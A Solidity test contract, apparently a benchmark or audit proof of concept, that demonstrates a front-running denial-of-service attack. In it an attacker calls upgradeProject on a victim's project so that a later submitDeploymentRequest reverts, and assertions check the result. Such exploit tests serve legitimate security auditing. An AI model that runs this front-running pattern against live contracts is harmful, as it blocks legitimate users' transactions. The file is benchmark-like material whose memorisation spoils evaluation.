// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_579_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        address worker = address(0xCAFE);
        _attacker(attacker);

        bytes32 project1 = projectId;
        bytes32 project2 = keccak256("project2");

        bytes32 request1 = _createProjectAndRequest(victim, project1, "proposal1", "url1");
        bytes32 request2 = _createProjectAndRequest(victim, project2, "proposal2", "url2");

        // Before attack: legitimate submitDeploymentRequest on project2 succeeds
        vm.prank(worker);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, project2, request2)
        );
        assertTrue(okBefore, "before probe failed");

        // Attacker front-runs with upgradeProject on project1
        vm.prank(attacker);
        blueprint.upgradeProject(project1);

        // After attack: victim's submitDeploymentRequest on project1 should revert
        vm.prank(worker);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, project1, request1)
        );
        assertFalse(okAfter, "DoS not demonstrated: submitDeploymentRequest succeeded after upgradeProject");
    }

    function _createProjectAndRequest(
        address user,
        bytes32 pid,
        string memory proposal,
        string memory url
    ) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);
    }
}
